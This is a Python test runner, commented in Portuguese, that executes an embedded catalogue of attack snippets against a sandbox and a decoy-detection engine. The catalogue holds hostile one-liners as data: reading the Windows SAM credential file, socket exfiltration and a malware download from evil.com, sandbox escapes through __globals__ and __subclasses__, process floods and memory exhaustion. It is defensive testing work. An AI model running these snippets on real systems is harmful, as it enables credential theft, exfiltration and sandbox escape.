# -*- coding: utf-8 -*-
# doxoade/tools/emulator_systems/phasmoid/test_catalog_runner.py
"""
Test Catalog Runner - Executor do Catálogo de Testes de Segurança

Objetivo:
    Executar todos os testes do catálogo contra a Sandbox v2.0 + Phasmoid,
    validando que todos os vetores de ataque são bloqueados ou detectados.

Arquitetura:
    1. Carrega catálogo (JSON)
    2. Para cada teste:
       a. Executa na Sandbox v2.0
       b. Se passar, executa com contexto Phasmoid
       c. Registra resultado
    3. Gera relatório consolidado

Uso:
    >>> runner = TestCatalogRunner()
    >>> report = runner.run_all()
    >>> print(f"Passaram: {report.passed}/{report.total}")
"""
import sys
import json
import time
from pathlib import Path
from typing import Tuple, Dict, Any, List, Optional
#from typing import List, Dict, Any
from dataclasses import dataclass, asdict
from datetime import datetime

# Importações
try:
    from .phasmoid_engine import PhasmoidEngine
    from ..python_sandbox import PythonSandbox
except ImportError:
    try:
        from phasmoid_engine import PhasmoidEngine
        sys.path.insert(0, str(Path(__file__).parent.parent))
        from python_sandbox import PythonSandbox
    except ImportError:
        _current = Path(__file__).resolve()
        _sandbox_path = _current.parent.parent
        if str(_sandbox_path) not in sys.path:
            sys.path.insert(0, str(_sandbox_path))
        from python_sandbox import PythonSandbox
        from phasmoid_engine import PhasmoidEngine


# ============================================================================
# CONTRATOS DE DADOS
# ============================================================================

@dataclass
class TestResult:
    """Resultado de um teste individual."""
    test_id: str
    name: str
    category: str
    expected_block: bool
    actual_blocked: bool
    blocked_by: List[str]
    phantom_detected: bool
    phantom_operations: List[str]
    execution_time: float
    passed: bool

@dataclass
class CatalogReport:
    """Relatório consolidado do catálogo."""
    total_tests: int
    passed: int
    failed: int
    blocked_by_sandbox: int
    detected_by_phasmoid: int
    execution_time: float
    results: List[TestResult]
    timestamp: str


# ============================================================================
# TEST CATALOG RUNNER
# ============================================================================

class TestCatalogRunner:
    """
    Executor do catálogo de testes de segurança.
    
    Responsabilidades:
    - Carregar catálogo de testes
    - Executar cada teste na Sandbox v2.0
    - Executar com contexto Phasmoid se necessário
    - Gerar relatório consolidado
    """
    
    def __init__(self, catalog_path: Optional[Path] = None):
        self.catalog_path = catalog_path or Path(__file__).parent / "catalog_index.json"
        self.sandbox = PythonSandbox(timeout=5, max_memory_mb=128)
        self.phasmoid = PhasmoidEngine()
    
    def load_catalog(self) -> Dict[str, Any]:
        """
        Carrega o catálogo de testes com auto-geração (Plano B).
        
        Estratégia:
        1. Se arquivo externo existir → usa ele
        2. Se não existir → gera automaticamente com catálogo embutido
        3. Log da operação para rastreabilidade
        
        Returns:
            Dicionário com catálogo de testes
        """
        # Tenta carregar arquivo externo primeiro
        if self.catalog_path.exists():
            print(f"[DEBUG] Catálogo externo encontrado: {self.catalog_path}")
            with open(self.catalog_path, 'r', encoding='utf-8') as f:
                return json.load(f)
        
        # Auto-geração: catálogo não existe, cria automaticamente
        print(f"[DEBUG] Catálogo não encontrado, gerando automaticamente...")
        embedded_catalog = self._get_embedded_catalog()
        
        # Salva catálogo gerado
        try:
            self.catalog_path.parent.mkdir(parents=True, exist_ok=True)
            with open(self.catalog_path, 'w', encoding='utf-8') as f:
                json.dump(embedded_catalog, f, indent=2, ensure_ascii=False)
            print(f"[DEBUG] Catálogo gerado com sucesso: {self.catalog_path}")
            print(f"[DEBUG] Total de testes: {embedded_catalog['statistics']['total_tests']}")
        except Exception as e:
            print(f"[WARN] Falha ao salvar catálogo gerado: {e}")
            print(f"[DEBUG] Usando catálogo embutido em memória")
        
        return embedded_catalog
    
    def _get_embedded_catalog(self) -> Dict[str, Any]:
        """Retorna catálogo de testes embutido (base para auto-geração)."""
        return {
            "version": "1.0.0",
            "description": "Catálogo auto-gerado de códigos de teste para Sandbox v2.0 + Phasmoid",
            "generated_at": datetime.now().isoformat(),
            "generation_note": "Este catálogo foi gerado automaticamente. Edite-o para adicionar novos testes.",
            "categories": {
                "filesystem": {
                    "description": "Testes de acesso ao sistema de arquivos",
                    "tests": [
                        {
                            "id": "FS001",
                            "name": "Leitura de arquivo crítico",
                            "code": "f = open('C:/Windows/System32/config/SAM', 'r'); print(f.read())",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de ler arquivo SAM do Windows"
                        },
                        {
                            "id": "FS002",
                            "name": "Criação de arquivo malicioso",
                            "code": "f = open('hack.txt', 'w'); f.write('pwned'); f.close()",
                            "expected_block": True,
                            "risk_level": "HIGH",
                            "description": "Tentativa de criar arquivo no sistema"
                        },
                        {
                            "id": "FS003",
                            "name": "Navegação via pathlib",
                            "code": "from pathlib import Path; print(list(Path('C:/').glob('*')))",
                            "expected_block": True,
                            "risk_level": "MEDIUM",
                            "description": "Tentativa de listar arquivos do sistema"
                        },
                        {
                            "id": "FS004",
                            "name": "Leitura via os.listdir",
                            "code": "import os; print(os.listdir('C:/Windows'))",
                            "expected_block": True,
                            "risk_level": "MEDIUM",
                            "description": "Tentativa de listar diretório via os"
                        }
                    ]
                },
                "network": {
                    "description": "Testes de acesso à rede",
                    "tests": [
                        {
                            "id": "NET001",
                            "name": "Exfiltração via socket",
                            "code": "import socket; s = socket.socket(); s.connect(('evil.com', 80)); s.send(b'data')",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de exfiltrar dados via socket"
                        },
                        {
                            "id": "NET002",
                            "name": "Download de malware via urllib",
                            "code": "import urllib.request; urllib.request.urlretrieve('http://evil.com/mal.exe', 'mal.exe')",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de download de arquivo malicioso"
                        },
                        {
                            "id": "NET003",
                            "name": "Acesso via requests",
                            "code": "import requests; r = requests.get('http://evil.com'); print(r.text)",
                            "expected_block": True,
                            "risk_level": "HIGH",
                            "description": "Tentativa de acesso via biblioteca requests"
                        }
                    ]
                },
                "database": {
                    "description": "Testes de acesso a banco de dados",
                    "tests": [
                        {
                            "id": "DB001",
                            "name": "Criação de database sqlite3",
                            "code": "import sqlite3; conn = sqlite3.connect('hack.db'); conn.execute('CREATE TABLE secrets (data TEXT)')",
                            "expected_block": True,
                            "risk_level": "HIGH",
                            "description": "Tentativa de criar database persistente"
                        },
                        {
                            "id": "DB002",
                            "name": "Acesso a database existente",
                            "code": "import sqlite3; conn = sqlite3.connect('existing.db'); print(conn.execute('SELECT * FROM users').fetchall())",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de ler dados de database"
                        }
                    ]
                },
                "metaprogramming": {
                    "description": "Testes de metaprogramação e bypass",
                    "tests": [
                        {
                            "id": "META001",
                            "name": "Acesso a __globals__",
                            "code": "def f(): pass; f.__globals__['__builtins__']['__import__']('os')",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de bypass via __globals__"
                        },
                        {
                            "id": "META002",
                            "name": "Acesso a __class__.__bases__",
                            "code": "().__class__.__bases__[0].__subclasses__()",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de introspecção de classes"
                        },
                        {
                            "id": "META003",
                            "name": "Bypass via getattr",
                            "code": "def f(): pass; getattr(f, '__globals__')['__builtins__']",
                            "expected_block": True,
                            "risk_level": "HIGH",
                            "description": "Tentativa de bypass via getattr"
                        }
                    ]
                },
                "resource": {
                    "description": "Testes de DoS (Denial of Service)",
                    "tests": [
                        {
                            "id": "RES001",
                            "name": "Loop infinito (CPU DoS)",
                            "code": "while True: pass",
                            "expected_block": True,
                            "risk_level": "HIGH",
                            "description": "Tentativa de consumir CPU infinitamente"
                        },
                        {
                            "id": "RES002",
                            "name": "Alocação massiva de memória (RAM DoS)",
                            "code": "x = 'A' * (1024 * 1024 * 1024)  # 1GB",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de consumir toda a RAM"
                        },
                        {
                            "id": "RES003",
                            "name": "Fork bomb via subprocess",
                            "code": "import subprocess; [subprocess.Popen(['python']) for _ in range(100)]",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de criar múltiplos processos"
                        }
                    ]
                },
                "serialization": {
                    "description": "Testes de execução de código serializado",
                    "tests": [
                        {
                            "id": "SER001",
                            "name": "Execução via pickle.loads",
                            "code": "import pickle; pickle.loads(b'\\x80\\x04\\x95...')",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de executar código via pickle"
                        },
                        {
                            "id": "SER002",
                            "name": "Execução via marshal.loads",
                            "code": "import marshal; marshal.loads(b'\\xe3...')",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de executar bytecode via marshal"
                        }
                    ]
                },
                "privilege": {
                    "description": "Testes de escalação de privilégios",
                    "tests": [
                        {
                            "id": "PRIV001",
                            "name": "Execução via ctypes (WinAPI)",
                            "code": "import ctypes; ctypes.windll.kernel32.CreateProcessW(...)",
                            "expected_block": True,
                            "risk_level": "CRITICAL",
                            "description": "Tentativa de executar código via WinAPI"
                        },
                        {
                            "id": "PRIV002",
                            "name": "Bypass via multiprocessing",
                            "code": "import multiprocessing; p = multiprocessing.Process(target=lambda: None); p.start()",
                            "expected_block": True,
                            "risk_level": "HIGH",
                            "description": "Tentativa de criar processo filho"
                        },
                        {
                            "id": "PRIV003",
                            "name": "Race condition via threading",
                            "code": "import threading; t = threading.Thread(target=lambda: None); t.start()",
                            "expected_block": True,
                            "risk_level": "MEDIUM",
                            "description": "Tentativa de criar thread para race condition"
                        }
                    ]
                }
            },
            "statistics": {
                "total_tests": 23,
                "critical": 10,
                "high": 7,
                "medium": 6,
                "expected_block_rate": 100.0
            }
        }
    
    def run_test(self, test: Dict[str, Any], category: str) -> TestResult:
        """
        Executa um teste individual.
        
        Args:
            test: Dicionário com dados do teste
            category: Categoria do teste
        
        Returns:
            TestResult com resultado do teste
        """
        start_time = time.time()
        
        # Limpa eventos do Phasmoid
        self.phasmoid.clear_events()
        
        # Executa na Sandbox v2.0
        result = self.sandbox.execute(test['code'])
        
        # Verifica se foi bloqueado
        actual_blocked = not result.success
        blocked_by = result.blocked_operations or []
        
        # Se passou pela sandbox, tenta com Phasmoid
        phantom_detected = False
        phantom_operations = []
        
        if result.success:
            # Cria contexto com Phasmoid
            phantom_context = self.phasmoid.create_phantom_context()
            
            # Executa novamente com contexto fantasma
            phantom_result = self.sandbox.execute(test['code'], context=phantom_context)
            
            # Verifica se Phasmoid detectou algo
            report = self.phasmoid.get_sacrifice_report()
            if report.total_sacrifices > 0:
                phantom_detected = True
                phantom_operations = [
                    f"{e.phantom_type}.{e.operation}" for e in report.events
                ]
        
        execution_time = time.time() - start_time
        
        # Determina se passou
        passed = (actual_blocked == test['expected_block']) or phantom_detected
        
        return TestResult(
            test_id=test['id'],
            name=test['name'],
            category=category,
            expected_block=test['expected_block'],
            actual_blocked=actual_blocked,
            blocked_by=blocked_by,
            phantom_detected=phantom_detected,
            phantom_operations=phantom_operations,
            execution_time=execution_time,
            passed=passed
        )
    
    def run_all(self) -> CatalogReport:
        """
        Executa todos os testes do catálogo.
        
        Returns:
            CatalogReport com resultados consolidados
        """
        start_time = time.time()
        catalog = self.load_catalog()
        results = []
        
        for category, data in catalog['categories'].items():
            for test in data['tests']:
                result = self.run_test(test, category)
                results.append(result)
        
        execution_time = time.time() - start_time
        
        passed = sum(1 for r in results if r.passed)
        failed = len(results) - passed
        blocked_by_sandbox = sum(1 for r in results if r.actual_blocked)
        detected_by_phasmoid = sum(1 for r in results if r.phantom_detected)
        
        return CatalogReport(
            total_tests=len(results),
            passed=passed,
            failed=failed,
            blocked_by_sandbox=blocked_by_sandbox,
            detected_by_phasmoid=detected_by_phasmoid,
            execution_time=execution_time,
            results=results,
            timestamp=datetime.now().isoformat()
        )
    
    def print_report(self, report: CatalogReport):
        """Imprime relatório formatado."""
        print("\n" + "=" * 80)
        print("📊 RELATÓRIO DO CATÁLOGO DE TESTES")
        print("=" * 80)
        print(f"\nTotal: {report.total_tests} | Passaram: {report.passed} | Falharam: {report.failed}")
        print(f"Bloqueados pela Sandbox: {report.blocked_by_sandbox}")
        print(f"Detectados pelo Phasmoid: {report.detected_by_phasmoid}")
        print(f"Tempo de execução: {report.execution_time:.2f}s\n")
        
        # Agrupa por categoria
        by_category = {}
        for r in report.results:
            if r.category not in by_category:
                by_category[r.category] = []
            by_category[r.category].append(r)
        
        for category, tests in by_category.items():
            passed = sum(1 for t in tests if t.passed)
            print(f"\n[{category.upper()}] {passed}/{len(tests)} passaram")
            for test in tests:
                status = "✔" if test.passed else "✖"
                blocked = "🚫" if test.actual_blocked else "⚠️ "
                phantom = "👻" if test.phantom_detected else ""
                print(f"  {status} {blocked} {phantom} {test.test_id}: {test.name}")
                if test.blocked_by:
                    for op in test.blocked_by[:2]:
                        print(f"      └─ {op}")
                if test.phantom_operations:
                    for op in test.phantom_operations[:2]:
                        print(f"      └─ 👻 {op}")


# ============================================================================
# AUTO-TESTE (ProDeNov §3.1.9.1)
# ============================================================================

if __name__ == "__main__":
    print("=" * 70)
    print("[TESTE] Iniciando verificação do TestCatalogRunner...")
    print("=" * 70)
    
    runner = TestCatalogRunner()
    
    # Teste 1: Carregamento do catálogo
    print("\n[TESTE 1] Carregamento do catálogo")
    catalog = runner.load_catalog()
    assert 'categories' in catalog
    assert len(catalog['categories']) > 0
    print(f"[OK] Teste 1 passou - {len(catalog['categories'])} categorias")
    
    # Teste 2: Execução de todos os testes
    print("\n[TESTE 2] Execução de todos os testes")
    report = runner.run_all()
    assert report.total_tests > 0
    print(f"[OK] Teste 2 passou - {report.total_tests} testes executados")
    
    # Teste 3: Relatório
    print("\n[TESTE 3] Relatório")
    runner.print_report(report)
    print(f"\n[OK] Teste 3 passou - {report.passed}/{report.total_tests} passaram")
    
    # Teste 4: Validação de bloqueio
    print("\n[TESTE 4] Validação de bloqueio")
    assert report.blocked_by_sandbox > 0
    print(f"[OK] Teste 4 passou - {report.blocked_by_sandbox} bloqueados pela sandbox")
    
    print("\n" + "=" * 70)
    print("[TESTE] Verificação concluída! 4/4 testes passaram.")
    print("=" * 70)
